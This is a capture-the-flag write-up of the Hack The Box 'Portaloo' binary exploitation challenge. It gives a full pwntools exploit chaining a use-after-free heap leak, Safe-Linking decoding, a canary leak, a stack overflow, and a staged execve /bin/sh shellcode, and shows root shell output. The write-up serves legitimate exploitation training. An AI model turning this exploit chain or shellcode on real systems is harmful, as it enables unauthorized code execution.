# Portaloo — HTB Binary Exploitation Write-up

> **Category:** Pwn / Binary Exploitation  
> **Architecture:** Linux x86-64  
> **Difficulty:** [Update after completion]  
> **Target:** Hack The Box  
> **Status:** Local exploitation verified

---

## 1. Challenge Overview

Portaloo is a Linux binary exploitation challenge involving heap manipulation and a stack-based buffer overflow.

The objective is to exploit memory corruption vulnerabilities to gain code execution.

The exploitation process involves:

- Heap allocation and deallocation.
- Use-After-Free (UAF) behavior.
- Heap address disclosure through Safe-Linking analysis.
- Stack canary disclosure.
- Stack-based buffer overflow.
- Shellcode execution.

## 2. Initial Enumeration

First, inspect the binary:

```bash
file portaloo
checksec --file=portaloo
strings -tx portaloo
```

The application provides the following menu:

```text
1. Create Portal
2. Destroy Portal
3. Upgrade Portal
4. Peek into the Void
5. Step into the portal
```

Relevant strings identified during analysis:

```text
Insert portal number:
Allocated portal %d
Portal %d destroyed successfully!
Enter data:
Coordinate: %d ---- Data: %.*s
Amazing option choosing
Any last words:
```

These strings helped identify the vulnerable input and memory-management operations.

## 3. Heap Analysis

The first step was to understand how portal objects were allocated and freed.

Using GDB:

```gdb
gdb ./portaloo
```

Inspect the allocation routine:

```gdb
disassemble create_portal
```

The heap allocation addresses showed that consecutive portal chunks were separated by `0x30` bytes.

Example:

```text
Portal 0: 0x57221af0a2a0
Portal 1: 0x57221af0a2d0
```

After freeing the portals, the `Peek into the Void` functionality exposed heap-related data.

### Safe-Linking Leak

The leaked pointer was decoded using the Safe-Linking relationship:

```python
encoded = u64(raw[:8].ljust(8, b'\x00'))

heap = encoded
for _ in range(6):
    heap = encoded ^ (heap >> 12)

assert heap & 0xfff == 0x2a0
```

This recovered the heap address used in the later exploitation stage.

## 4. Stack Canary Leak

The `Step into the portal` functionality exposed a vulnerable input path.

A controlled input was used to disclose the stack canary:

```python
p.send(b'A' * 72 + b'B')
```

The canary was extracted from the resulting output:

```python
canary = u64(b'\x00' + tail[73:80])
```

The first byte of the stack canary is null, so it was restored manually.

Example:

```text
Stack Canary: 0x85a7c3a433a04200
```

## 5. Exploitation Strategy

The exploit was developed in multiple stages:

1. Allocate two portal objects.
2. Free the portal objects.
3. Trigger the heap disclosure.
4. Decode the Safe-Linking pointer.
5. Prepare the first-stage loader.
6. Leak the stack canary.
7. Restore the canary in the overflow payload.
8. Redirect execution to the controlled heap address.
9. Send the second-stage shellcode.
10. Obtain command execution.

### Stack Payload

```python
payload = (
    b'A' * 72 +
    p64(canary) +
    b'B' * 8 +
    p64(heap) +
    b'C' * 8
)

assert len(payload) == 104
```

### Stage 1 — Loader

```python
loader = bytes.fromhex(
    '31c0'
    '31ff'
    '31d2'
    '488d3506000000'
    'b240'
    '0f05'
    'ffe6'
)

p.send(loader.ljust(21, b'\x90'))
```

### Stage 2 — Shellcode

```python
shellcode = bytes.fromhex(
    '4831f6'
    '56'
    '48bf2f62696e2f2f7368'
    '57'
    '545f'
    'b03b'
    '99'
    '0f05'
)

p.send(shellcode.ljust(64, b'\x90'))
```

## 6. Full Python Exploit

Save the exploit as:

```bash
nano exploit.py
```

```python
#!/usr/bin/env python3

from pwn import *
import sys
import time

context.arch = 'amd64'
context.log_level = 'info'

HOST = '154.57.164.69'
PORT = 33507

REMOTE = 'REMOTE' in sys.argv[1:]

if REMOTE:
    log.info(f'Connecting to {HOST}:{PORT}')
    p = remote(HOST, PORT)
else:
    log.info('Starting local process')
    p = process('./portaloo')


def choose(option):
    p.sendline(str(option).encode())


def portal(action, index):
    choose(action)
    p.recvuntil(b'Insert portal number:')
    p.sendline(str(index).encode())
    p.recvuntil(b'> ')


try:
    p.recvuntil(b'> ')

    # Heap allocation
    portal(1, 0)
    portal(1, 1)

    log.info('Two portals allocated')

    # Free portals
    portal(2, 0)
    portal(2, 1)

    log.info('Both portals freed')

    # Heap leak
    choose(4)
    out = p.recvuntil(b'> ')

    marker = b'Coordinate: 1 ---- Data: '
    assert marker in out

    raw = out.split(marker, 1)[1]
    raw = raw.split(b'\n', 1)[0]

    encoded = u64(raw[:8].ljust(8, b'\x00'))

    heap = encoded
    for _ in range(6):
        heap = encoded ^ (heap >> 12)

    assert heap & 0xfff == 0x2a0

    log.success(f'Heap: {hex(heap)}')

    # Install stage-1 loader
    choose(3)

    p.recvuntil(b'Insert portal number:')
    p.sendline(b'0')

    p.recvuntil(b'Enter data:')

    loader = bytes.fromhex(
        '31c0'
        '31ff'
        '31d2'
        '488d3506000000'
        'b240'
        '0f05'
        'ffe6'
    )

    p.send(loader.ljust(21, b'\x90'))
    p.recvuntil(b'> ')

    # Stack canary leak
    choose(5)
    p.recvuntil(b'> ')

    p.send(b'A' * 72 + b'B')

    data = p.recvuntil(b'Any last words:')

    prefix = b'[!] Amazing option choosing '
    assert prefix in data

    tail = data.split(prefix, 1)[1]

    assert tail.startswith(b'A' * 72 + b'B')

    canary = u64(b'\x00' + tail[73:80])

    log.success(f'Canary: {hex(canary)}')

    # Stack overflow
    payload = (
        b'A' * 72 +
        p64(canary) +
        b'B' * 8 +
        p64(heap) +
        b'C' * 8
    )

    assert len(payload) == 104

    p.send(payload)
    time.sleep(0.2)

    # Stage-2 shellcode
    shellcode = bytes.fromhex(
        '4831f6'
        '56'
        '48bf2f62696e2f2f7368'
        '57'
        '545f'
        'b03b'
        '99'
        '0f05'
    )

    p.send(shellcode.ljust(64, b'\x90'))

    log.success('Exploit payload sent')

    p.interactive()

except EOFError:
    log.failure('Connection closed')

except Exception as e:
    log.failure(str(e))
    raise

finally:
    p.close()
```

## 7. Running the Exploit

### Local

```bash
python3 exploit.py
```

### Remote

```bash
python3 exploit.py REMOTE
```

Expected remote connection message:

```text
[*] Connecting to 154.57.164.69:33507
```

## 8. Verification

After obtaining a shell:

```bash
id
whoami
pwd
ls -la
```

Expected local verification:

```text
uid=0(root) gid=0(root) groups=0(root)
```

**Note:** Root shell execution was verified locally. Remote exploitation against the listed HTB instance has not yet been independently confirmed.

## 9. Key Takeaways

This challenge demonstrates several important binary exploitation concepts:

- Understanding heap allocation and deallocation.
- Identifying Use-After-Free behavior.
- Analyzing glibc Safe-Linking.
- Recovering stack canaries through information disclosure.
- Building controlled stack-overflow payloads.
- Redirecting execution to controlled memory.
- Combining multiple vulnerabilities into a working exploit chain.

---

**Author:** MD Monirul Islam (MD.MUNNA)  
**GitHub:** [MR-R00TX](https://github.com/MR-R00TX)  
**Focus:** Binary Exploitation | Red Teaming | CTF | Penetration Testing

*Trust nothing. Verify everything.*

